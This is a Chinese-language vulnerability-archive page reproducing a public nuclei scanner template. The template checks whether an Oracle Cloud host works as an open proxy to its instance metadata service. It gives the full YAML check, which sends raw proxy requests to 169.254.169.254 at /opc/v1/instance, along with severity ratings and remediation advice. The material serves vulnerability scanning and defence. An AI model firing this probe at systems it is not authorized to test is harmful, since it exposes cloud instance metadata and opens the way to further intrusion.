---
title: 'metadata-service-oracle: Oracle Cloud Metadata Service Check'
cve: ''
severity: 高危
type: ''
vendor: oracle
product: metadata service oracle
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/proxy/metadata-oracle.yaml
biupoc_url: https://poc.biu.life/ti/ui7h6rQ61dXn8cYDyD2lAfvejdjkmjwh79lS415p1N51YWAS-9Hbl3aAtJJU2_xwBcRs_5YSW3ggzbn6eBHZW4v860T5ilw
references:
- https://docs.oracle.com/iaas/Content/Compute/Tasks/gettingmetadata.htm
- https://oc-blog.com/2018/12/09/where-am-i/
- https://medium.com/@francisco.alvarez.rabanal/fun-with-oci-instances-metadata-terraform-and-oci-cli-417fbb6d1975
- https://docs.oracle.com/en-us/iaas/private-cloud-appliance/cmn/compute/retrieving-instance-metadata-from-within-the-instance.htm
- https://bowers.github.io/Instance-Metadata-Service/
- https://techgoeasy.com/how-to-retrieve-instance-metadata-from-server/
- https://www.scribd.com/document/750003702/nykaa
---

# metadata-service-oracle: Oracle Cloud Metadata Service Check

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ui7h6rQ61dXn8cYDyD2lAfvejdjkmjwh79lS415p1N51YWAS-9Hbl3aAtJJU2_xwBcRs_5YSW3ggzbn6eBHZW4v860T5ilw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：metadata service oracle
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The Oracle cloud host is configured as a proxy which allows access to the instance metadata IMDSv1 service. This could allow significant access to the host/infrastructure.

## PoC

```yaml
id: metadata-service-oracle

# This attack abuses a misconfigured proxy that allows access to the metadata
# IP or a name which resolves to the IP. A standard proxy request is made to
# the proxy using the full metadata URL, which the proxy will fulfill to its
# own metadata service.
#
# The proxy may also be vulnerable to host/port enumeration on localhost or
# inside the private network.
info:
  name: Oracle Cloud Metadata Service Check
  author: sullo
  severity: critical
  description: The Oracle cloud host is configured as a proxy which allows access to the instance metadata IMDSv1 service. This could allow significant access to the host/infrastructure.
  remediation: Disable the proxy or restrict configuration to only allow access to approved hosts/ports. Upgrade to IMDSv2 if possible.
  reference:
    - https://docs.oracle.com/en-us/iaas/Content/Compute/Tasks/gettingmetadata.htm
    - https://blog.projectdiscovery.io/abusing-reverse-proxies-metadata/
    - https://www.mcafee.com/blogs/enterprise/cloud-security/how-an-attacker-could-use-instance-metadata-to-breach-your-app-in-aws/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N
    cvss-score: 9.3
    cwe-id: CWE-441
  metadata:
    max-request: 2
  tags: exposure,config,oracle,proxy,misconfig,metadata,vuln

http:
  - raw:
      - |+
        GET http://{{hostval}}/opc/v1/instance HTTP/1.1
        Host: {{hostval}}
        Metadata: true

    payloads:
      hostval:
        - aws.oast.online
        - 169.254.169.254
    unsafe: true
    matchers:
      - type: word
        part: body
        words:
          - "availabilityDomain"
# digest: 4b0a004830460221009082a1fae56b01c5e6ab3f0b685bf6de7a6e424dc0b556b670d10256ce02032902210098fd181e019c54d86b711e8eb768393c23b21cc66bd66aab07eaaf8d457cf89f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_metadata-service-oracle-oracle-cloud-metadata-service-check.yaml`](../../pocs/2025/2025_metadata-service-oracle-oracle-cloud-metadata-service-check.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/proxy/metadata-oracle.yaml
- https://docs.oracle.com/iaas/Content/Compute/Tasks/gettingmetadata.htm
- https://oc-blog.com/2018/12/09/where-am-i/
- https://medium.com/@francisco.alvarez.rabanal/fun-with-oci-instances-metadata-terraform-and-oci-cli-417fbb6d1975
- https://docs.oracle.com/en-us/iaas/private-cloud-appliance/cmn/compute/retrieving-instance-metadata-from-within-the-instance.htm
- https://bowers.github.io/Instance-Metadata-Service/
- https://techgoeasy.com/how-to-retrieve-instance-metadata-from-server/
- https://www.scribd.com/document/750003702/nykaa
